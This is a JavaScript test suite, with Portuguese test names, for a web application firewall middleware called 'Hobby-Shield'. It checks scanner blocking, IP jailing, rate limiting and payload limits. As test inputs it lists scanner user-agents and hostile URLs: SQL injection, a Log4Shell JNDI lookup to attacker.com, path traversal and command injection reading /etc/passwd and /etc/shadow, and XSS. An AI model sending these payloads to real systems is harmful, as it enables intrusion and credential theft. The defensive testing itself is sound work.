import { test, describe, beforeEach } from 'node:test';
import assert from 'node:assert/strict';
import {
  enforceHobbyShield,
  ipBlacklistJail,
  ipRateLimitTable,
  SHIELD_CONFIG,
  getHobbyShieldAudit
} from '../src/hobby-shield.js';

function createMockReqRes(options = {}) {
  const req = {
    headers: {
      'x-forwarded-for': options.ip || '198.51.100.1',
      'user-agent': options.userAgent || 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
      ...(options.headers || {})
    },
    url: options.url || '/',
    method: options.method || 'GET',
    body: options.body || null
  };

  const res = {
    statusCode: 200,
    headers: {},
    body: null,
    setHeader(key, value) {
      this.headers[key.toLowerCase()] = value;
    },
    status(code) {
      this.statusCode = code;
      return this;
    },
    json(data) {
      this.body = data;
      return this;
    },
    end(data) {
      if (typeof data === 'string') {
        try {
          this.body = JSON.parse(data);
        } catch {
          this.body = data;
        }
      } else {
        this.body = data;
      }
      return this;
    }
  };

  return { req, res };
}

describe('🛡️ DevSecOps Hobby-Shield & WAF Security Suite', () => {
  beforeEach(() => {
    ipBlacklistJail.clear();
    ipRateLimitTable.clear();
  });

  test('deve permitir requisições legítimas e aplicar headers militares', () => {
    const { req, res } = createMockReqRes({
      ip: '198.51.100.1',
      userAgent: 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36'
    });

    const allowed = enforceHobbyShield(req, res);

    assert.equal(allowed, true, 'Requisição legítima deve ser autorizada');
    assert.equal(res.headers['x-shield-armor'], 'MILITARY_GRADE_DEVSECOPS');
    assert.equal(res.headers['x-frame-options'], 'DENY');
    assert.equal(res.headers['x-content-type-options'], 'nosniff');
    assert.equal(res.headers['strict-transport-security'], 'max-age=63072000; includeSubDomains; preload');
  });

  test('deve interceptar e bloquear scanners ofensivos conhecidos (sqlmap, nikto, nuclei, nmap)', () => {
    const offensiveScanners = [
      'sqlmap/1.6.4#stable',
      'Mozilla/5.0 nikto/2.1.6',
      'nuclei - v2.9.0 (https://github.com/projectdiscovery/nuclei)',
      'masscan/1.3',
      'Nmap Scripting Engine'
    ];

    for (const scannerUA of offensiveScanners) {
      ipBlacklistJail.clear();
      const ip = `203.0.113.${Math.floor(Math.random() * 200) + 1}`;
      const { req, res } = createMockReqRes({
        ip,
        userAgent: scannerUA,
        url: '/'
      });

      const allowed = enforceHobbyShield(req, res);

      assert.equal(allowed, false, `Scanner '${scannerUA}' deve ser bloqueado`);
      assert.equal(res.statusCode, 403, 'Deve retornar HTTP 403');
      assert.equal(res.body.shield, 'MILITARY_GRADE_DEVSECOPS_ACTIVE');
      assert.equal(res.body.code, 'MALICIOUS_SCANNER_BLOCKED');
      assert.equal(ipBlacklistJail.has(ip), true, 'IP do atacante deve ser isolado na Jail');
    }
  });

  test('deve detectar tentativas de SQL Injection, Log4Shell, XSS e Path Traversal', () => {
    const maliciousVectors = [
      "/api/data?id=1' UNION SELECT NULL, username, password FROM users--",
      '/api/test?q=${jndi:ldap://attacker.com/a}',
      '/static/../../../../etc/passwd',
      '/?q=<script>alert(document.cookie)</script>',
      '/api/exec?cmd=;cat%20/etc/shadow'
    ];

    for (const vector of maliciousVectors) {
      ipBlacklistJail.clear();
      const ip = `192.0.2.${Math.floor(Math.random() * 200) + 1}`;
      const { req, res } = createMockReqRes({
        ip,
        url: vector
      });

      const allowed = enforceHobbyShield(req, res);

      assert.equal(allowed, false, `Vetor malicioso '${vector}' deve ser neutralizado`);
      assert.equal(res.statusCode, 403);
      assert.equal(ipBlacklistJail.has(ip), true, 'Atacante deve ser jogado na Jail');
    }
  });

  test('deve bloquear sondagens de arquivos sensíveis (.env, .git, wp-admin)', () => {
    const probePaths = ['/.env', '/.git/config', '/wp-admin/install.php', '/phpmyadmin', '/actuator/health'];

    for (const probePath of probePaths) {
      ipBlacklistJail.clear();
      const ip = `198.51.100.${Math.floor(Math.random() * 200) + 1}`;
      const { req, res } = createMockReqRes({
        ip,
        url: probePath
      });

      const allowed = enforceHobbyShield(req, res);

      assert.equal(allowed, false, `Sondagem '${probePath}' deve ser barrada`);
      assert.equal(res.statusCode, 403);
      assert.equal(res.body.code, 'PROBE_EXPLOIT_BLOCKED');
      assert.equal(ipBlacklistJail.has(ip), true);
    }
  });

  test('deve manter IP em Jail por 15 minutos e rejeitar qualquer tráfego subsequente', () => {
    const attackerIp = '203.0.113.88';

    // 1ª requisição: ataque direto com scanner
    const { req: req1, res: res1 } = createMockReqRes({
      ip: attackerIp,
      userAgent: 'sqlmap/1.5'
    });
    const allowed1 = enforceHobbyShield(req1, res1);
    assert.equal(allowed1, false);
    assert.equal(res1.statusCode, 403);

    // 2ª requisição: o mesmo atacante tenta mudar o User-Agent para Chrome legítimo
    const { req: req2, res: res2 } = createMockReqRes({
      ip: attackerIp,
      userAgent: 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)',
      url: '/'
    });
    const allowed2 = enforceHobbyShield(req2, res2);

    assert.equal(allowed2, false, 'IP jaileado não deve passar mesmo disfarçado de Chrome');
    assert.equal(res2.statusCode, 403);
    assert.equal(res2.headers['x-security-action'], 'IP_JAILED');
    assert.equal(res2.body.error, 'ACCESS_DENIED_BY_SECURITY_SHIELD');
  });

  test('deve barrar requisições que excedam o teto seguro de 64KB (mitigação DoS / Buffer)', () => {
    const { req, res } = createMockReqRes({
      ip: '192.0.2.77',
      headers: { 'content-length': '70000' } // > 65536 bytes
    });

    const allowed = enforceHobbyShield(req, res);

    assert.equal(allowed, false);
    assert.equal(res.statusCode, 413, 'Deve responder HTTP 413 Payload Too Large');
    assert.equal(res.body.error, 'PAYLOAD_EXCEEDS_SECURITY_CEILING');
  });

  test('deve isolar tráfego que ultrapassa o Burst Limiter (máximo 6 reqs em 3s)', () => {
    const burstIp = '198.51.100.77';

    for (let i = 0; i < 6; i++) {
      const { req, res } = createMockReqRes({ ip: burstIp });
      const allowed = enforceHobbyShield(req, res);
      assert.equal(allowed, true, `Req ${i + 1} dentro do burst deve ser aceita`);
    }

    // 7ª requisição em rajada imediata
    const { req: floodReq, res: floodRes } = createMockReqRes({ ip: burstIp });
    const floodAllowed = enforceHobbyShield(floodReq, floodRes);

    assert.equal(floodAllowed, false, '7ª requisição imediata deve ser barrada pelo Burst Limiter');
    assert.equal(floodRes.statusCode, 403);
    assert.equal(floodRes.body.code, 'BURST_FLOOD_ISOLATION');
    assert.equal(ipBlacklistJail.has(burstIp), true, 'IP que fez flood deve ser banido na Jail');
  });

  test('deve fornecer painel de auditoria devsecops completo com métricas', () => {
    const audit = getHobbyShieldAudit();

    assert.equal(audit.status, 'ACTIVE_ARMORED_MILITARY_GRADE');
    assert.equal(audit.security_engine, 'Q1_DEVSECOPS_ULTRA_PROTECT');
    assert.ok(audit.stats.total_attacks_blocked >= 0);
    assert.ok(Array.isArray(audit.defense_layers));
    assert.equal(audit.defense_layers.length, 8);
  });
});
